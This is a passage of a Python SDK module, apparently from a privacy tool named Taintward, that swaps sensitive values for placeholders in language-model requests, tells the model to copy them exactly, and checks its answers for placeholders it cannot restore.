    """Restore placeholders with ``pmap`` (default: the current run's map).

    Use it for output the adapters do not restore themselves, for example
    text you collected from a stream."""
    pmap = pmap if pmap is not None else current()
    return pmap.restore(value) if pmap is not None else value


# ---------------------------------------------------------------------------
# Helping the model, and checking its answer
# ---------------------------------------------------------------------------

log = logging.getLogger("taintward.sdk")

# Short on purpose: it is added to every request that has placeholders.
INSTRUCTION = (
    "Some values in this conversation were replaced by placeholders: {names}. "
    "Later messages can have more of them. "
    "Each one stands for a real value that was already given, so it is not a blank "
    "to fill in and it is safe to repeat. Copy each placeholder exactly as written, "
    "with the angle brackets, wherever you need that value: in text, lists, JSON, "
    "code and tool call arguments. Keep placeholders unchanged when you translate. "
    "Do not invent new placeholders and do not ask for the real values."
)
_INSTRUCTION_MAX = 20  # placeholders named in the instruction


class PlaceholderRestoreError(RuntimeError):
    """Strict mode: the model's answer has placeholders that could not be
    restored. ``lost`` and ``unknown`` hold the placeholder forms (never
    values)."""

    def __init__(self, lost: list[str], unknown: list[str]):
        self.lost, self.unknown = lost, unknown
        super().__init__(
            "model answer has placeholders that could not be restored: "
            + ", ".join((lost + unknown)[:10]))


def placeholders_in(value: Any) -> list[str]:
    """Canonical placeholders found in a request payload, in order of first
    appearance (exact forms only: this is what Taintward itself wrote)."""
    out: dict[str, None] = {}

    def walk(v: Any, depth: int = 0) -> None:
        if depth > 64:
            return
        if isinstance(v, str):
            for m in PLACEHOLDER_RE.finditer(v):
                out.setdefault(_canonical(m), None)
        elif isinstance(v, Mapping):
            for x in v.values():
                walk(x, depth + 1)
        elif isinstance(v, (list, tuple)):
            for x in v:
                walk(x, depth + 1)
        else:
            content = getattr(v, "content", None)  # LangChain messages
            if content is not None:
                walk(content, depth + 1)
            for name in ("tool_calls", "additional_kwargs"):
                if getattr(v, name, None):
                    walk(getattr(v, name), depth + 1)

    walk(value)
    return list(out)


def instruction_for(names: list[str]) -> str:
    """The system line that asks the model to copy ``names`` exactly."""
    shown = names[:_INSTRUCTION_MAX]
    text = ", ".join(shown) + (", ..." if len(names) > len(shown) else "")
    return INSTRUCTION.format(names=text)


def note_for(line: str) -> str:
    """The same line as a text in the conversation, not in the system prompt."""
    return f"Note from the application: {line[:1].lower()}{line[1:]}"


def _strings_and_json(value: Any, level: int = 0) -> Iterator[str]:
    """Every string in ``value`` that may hold a placeholder form, and the
    strings inside one that may be a JSON document (tool call arguments):
    restore reads those decoded, where "\\nPERSON_1" is a bare PERSON_1."""
    for s, _ in _strings(value):
        escaped = "\\" in s
        if escaped or _TOLERANT_RE.search(s) or _GLUED_RE.search(s):
            yield s
        if escaped and level <= _JSON_LEVELS and s.lstrip()[:1] in ("{", "["):
            for _, part, _ in _json_parts(s):
                yield from _strings_and_json(part.text, level + 1)


def _strings(value: Any, json_content: bool = False, depth: int = 0) -> Iterator[tuple[str, str]]:
    """Every string in ``value``, and its kind (see ``_diagnose``)."""
    if depth > 64:
        return
    if isinstance(value, str):
        yield value, "text"
    elif isinstance(value, Mapping):
        kind = value.get("type")
        for k, v in value.items():
            if isinstance(k, str):
                yield k, "key"
            if _is_thinking(kind, k, v):
                yield v, "thinking"
            elif _is_json_field(k, v, json_content):
                yield v, "json"
            else:
                yield from _strings(v, json_content, depth + 1)
    elif isinstance(value, (list, tuple)):
        for v in value:
            yield from _strings(v, json_content, depth + 1)


def _is_thinking(kind: Any, name: Any, value: Any) -> bool:
    """Is the field ``name`` a text that the provider signs: of a thinking
    block, or of a summary of the conversation (``compaction``)? ``kind``: the
    block's type (``reasoning``: LangChain's v1 format)."""
    return isinstance(value, str) and (
        kind == name and name in ("thinking", "reasoning") or kind == "compaction" and name == "content")


def _is_json_field(name: Any, value: Any, json_content: bool = False) -> bool:
    """Is this field of a model's answer JSON for a program (``restore_json``)?"""
    return isinstance(value, str) and (name == "arguments" or json_content and name in ("content", "text"))


def check_output(pmap: PlaceholderMap, raw_output: Any, *, span: Any = None,
                 strict: bool = False, spaced: bool = True,
                 json_content: bool = False) -> dict[str, list[str]]:
    """Check a model answer (the placeholder version, before restore).

    Records ``taintward.placeholders.repaired`` / ``.lost`` / ``.unknown`` /
    ``.blocked`` on ``span`` (placeholder forms only, never values), logs a
    warning when something could not be restored, and raises
    ``PlaceholderRestoreError`` in strict mode. Blocked placeholders (inside
    a link address, gap G1) are logged but never raise. ``spaced=False`` for
    a streamed answer (see ``PlaceholderMap.diagnose``). ``json_content``:
    as in ``PlaceholderMap.restore_inplace``."""
    found: dict[str, list[str]] = {"repaired": [], "lost": [], "unknown": [], "blocked": []}
    for s, kind in _strings(raw_output, json_content):
        for k, v in pmap._diagnose(s, spaced, kind).items():
            found[k].extend(v)
    if span is not None:
        for k, v in found.items():
            if v:
                try:
                    span.set_attribute(f"taintward.placeholders.{k}", list(dict.fromkeys(v))[:20])
                except Exception:  # pragma: no cover - a span that is already ended
                    pass
    if found["lost"] or found["unknown"]:
        log.warning("taintward: model answer has placeholders that could not be restored "
                    "(lost: %s; unknown: %s)", found["lost"][:5], found["unknown"][:5])
        if strict:
            raise PlaceholderRestoreError(found["lost"], found["unknown"])
    if found["blocked"]:
        log.warning("taintward: placeholders inside link addresses were not restored: %s",
                    found["blocked"][:5])
    return found


__all__ = [
    "PLACEHOLDER_RE", "PlaceholderMap", "KnownSpan", "label_for",
    "current", "activate", "deactivate", "scope", "restore",
    "INSTRUCTION", "PlaceholderRestoreError", "placeholders_in", "instruction_for",
    "check_output", "in_url", "StreamRestorer",
]
